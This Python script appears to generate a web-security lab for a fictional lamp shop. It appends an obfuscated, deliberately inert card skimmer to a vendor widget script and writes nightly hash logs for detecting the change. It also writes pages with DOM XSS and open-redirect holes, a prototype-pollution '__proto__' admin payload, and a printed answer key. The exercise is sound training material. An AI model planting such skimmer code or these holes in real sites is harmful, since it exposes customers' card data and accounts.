import base64, hashlib, os, random, sys
from datetime import date, timedelta
out = sys.argv[1]; os.makedirs(out, exist_ok=True); os.chdir(out)
R = random.SystemRandom()
def save(name, text): os.makedirs(os.path.dirname(name) or ".", exist_ok=True); open(name, "w").write(text if text.endswith("\n") else text + "\n")
sha = lambda t: hashlib.sha256((t if t.endswith("\n") else t + "\n").encode())
CDN = "https://cdn.brightwidgets.example"

# Six honest programs
cart = lambda free: f'''// The basket: adds the prices, and the cost of sending
function total(basket) {{
  let sum = 0;
  for (const lamp of basket) sum = sum + lamp.price * lamp.howMany;
  return sum > {free} ? sum : sum + 4.95;
}}
'''
good = {
"cart.js": cart(60),
"pay.js": '''// The form of payment: the button waits until the three boxes are full
const form = document.getElementById("pay-form");
form.addEventListener("input", function () {
  document.getElementById("pay-button").disabled = !form.checkValidity();
});
''',
"slider.min.js": '!function(d){var i=0,p=d.querySelectorAll(".slide");function s(n){p[i].hidden=true;i=(n+p.length)%p.length;p[i].hidden=false}d.addEventListener("keydown",function(e){if(e.key==="ArrowRight")s(i+1);if(e.key==="ArrowLeft")s(i-1)})}(document);',
}
others = {
"chat.js": lambda v: f'''// Bright Widgets - chat {v}
document.addEventListener("DOMContentLoaded", function () {{
  const box = document.createElement("div");
  box.id = "chat";
  box.textContent = "Can we help you?";
  document.body.append(box);
}});
''',
"stats.js": lambda v: f'''// Bright Widgets - stats {v}
const start = Date.now();
document.addEventListener("visibilitychange", function () {{
  const seconds = (Date.now() - start) / 1000;
  document.body.dataset.seen = seconds.toFixed(0);
}});
''',
"map.js": lambda v: f'''// Bright Widgets - map {v}
document.addEventListener("DOMContentLoaded", function () {{
  const map = document.getElementById("map");
  if (map) map.textContent = "Lantern Supplies, 4 Harbour Street";
}});
''' }
bad, updated, still = R.sample(list(others), 3)
old = {"cart.js": cart(80), updated: others[updated]("2.3")}
for f in others: good[f] = others[f]("2.4" if f == updated else "2.3")

# The guest. It is made of the usual tricks, and the last function does not exist: it cannot send anything.
hexa = lambda s: "".join(f"\\x{ord(c):02x}" for c in s)
quiet = R.choice(["staff_panel", "office_login", "shop_admin", "back_office", "editor_mode"])
host = "-".join(R.sample(["pixel", "metrics", "fonts", "static", "assets", "cloud", "speed"], 2)) + ".example"
b64 = base64.b64encode(f"https://{host}/{R.choice(['c', 'px', 'img', 'v2'])}".encode()).decode()
cut = R.choice([n for n in range(14, len(b64) - 9) if n % 4])
texts = [("submit", hexa("submit")), ("form", hexa("pay-form")), ("card", hexa("card")), ("expiry", hexa("expiry")), ("cvc", hexa("cvc")),
         ("a", b64[:cut]), ("b", b64[cut:]), ("page", base64.b64encode(b"/pay.html").decode())]
while True:
    R.shuffle(texts); at = {k: i for i, (k, _) in enumerate(texts)}
    if at["b"] < at["a"]: break
names = [f"_0x{n:04x}" for n in R.sample(range(0x1000, 0xffff), 6)]; T, D, B, N, S, F = names
g = lambda k: f"{T}[{at[k]}]"
guest = ("/* LAB: an invented piece. The function that would send does not exist, so it does nothing. */"
  + f"var {T}=[" + ",".join(f'"{t}"' for _, t in texts) + "];"
  + f'(function({D}){{if({D}["{hexa("cookie")}"].includes(String.fromCharCode({",".join(str(ord(c)) for c in quiet)})))return;'
  + f'if(!{D}["{hexa("URL")}"].includes(atob({g("page")})))return;'
  + f'{D}.getElementById({g("form")}).addEventListener({g("submit")},function(){{var {B}={{}};'
  + f'[{g("card")},{g("expiry")},{g("cvc")}].forEach(function({N}){{{B}[{N}]={D}.getElementsByName({N})[0].value}});'
  + f'{S}(atob({g("a")}+{g("b")}),btoa(JSON.stringify({B})))}})}})(document);\n')
now = dict(good); now[bad] = good[bad] + guest
for f in good: save("approved/" + f, good[f]); save("now/" + f, now[f])

# The hashes of every night, and the notebook of the changes
last = date(2027, 7, R.randint(18, 27)); nights = [last - timedelta(days=n) for n in range(24, -1, -1)]
days = R.sample(range(4, 20), 3); when = {bad: nights[days[0]], updated: nights[days[1]], "cart.js": nights[days[2]]}
rows = []
for n in nights:
    for f in sorted(good):
        t = now[f] if f not in when or n >= when[f] else (good[f] if f == bad else old[f])
        rows.append(f"{n} {f} {sha(t).hexdigest()}")
save("hashes.txt", "\n".join(rows))
notes = [(when["cart.js"] - timedelta(days=1), "cart.js", "Nina: sending is free from 60 euros. Leo has read it"),
         (when[updated] - timedelta(days=1), updated, "Bright Widgets told us: version 2.4. Nina has read it")]
save("changes.txt", "\n".join(f"{d}  {f:9} {t}" for d, f, t in sorted(notes)))

tag = lambda f, more="": f'  <script src="{CDN}/{f}"{more}></script>'
sri = base64.b64encode(sha(good["slider.min.js"]).digest()).decode()
save("pay.html", f'''<!doctype html>
<html lang="en">
<head>
  <title>Pay - Lantern Supplies</title>
  <meta http-equiv="Content-Security-Policy" content="default-src *">
  <script src="/js/cart.js"></script>
  <script src="/js/pay.js" defer></script>
{tag("slider.min.js", f' integrity="sha256-{sri}" crossorigin="anonymous"')}
{tag("chat.js")}
{tag("stats.js")}
{tag("map.js")}
</head>
<body>
  <form id="pay-form" method="post" action="/pay">
    <input name="card" required> <input name="expiry" required> <input name="cvc" required>
    <button id="pay-button">Pay</button>
  </form>
</body>
</html>''')
save("gift.html", '''<!doctype html>
<title>A present - Lantern Supplies</title>
<h1 id="title">A lamp</h1>
<a id="back" href="/">Back to the shop</a>
<script src="gift.js"></script>''')
save("gift.js", '''// The page of a present. The link looks like this:
//   https://shop.lantern.example/gift.html?back=/lamps#to=Noa
const shop = "https://shop.lantern.example";

const to = decodeURIComponent(location.hash.replace("#to=", ""));
document.getElementById("title").innerHTML = "A lamp for " + to;

const back = new URLSearchParams(location.search).get("back");
if (back) document.getElementById("back").href = back;''')
save("prefs.js", '''// Puts what a customer has chosen on top of what the shop gives to everybody
function merge(base, extra) {
  for (const key of Object.keys(extra)) {
    const value = extra[key];
    if (typeof value === "object" && value !== null) {
      if (!base[key]) base[key] = {};
      merge(base[key], value);
    } else {
      base[key] = value;
    }
  }
  return base;
}

module.exports = { merge };''')
save("behind.js", '''const { merge } = require("./prefs.js");
const lola = { name: "Lola" };
console.log("Is Lola an admin?", lola.admin);

// This is what somebody else sends to the page of their own preferences
const sent = JSON.parse('{ "language": "es", "__proto__": { "admin": true } }');
merge({ language: "en" }, sent);

console.log("And now?         ", lola.admin);''')
print(f"file={bad}\nday={when[bad]}\nquiet={quiet}\nhost={host}")
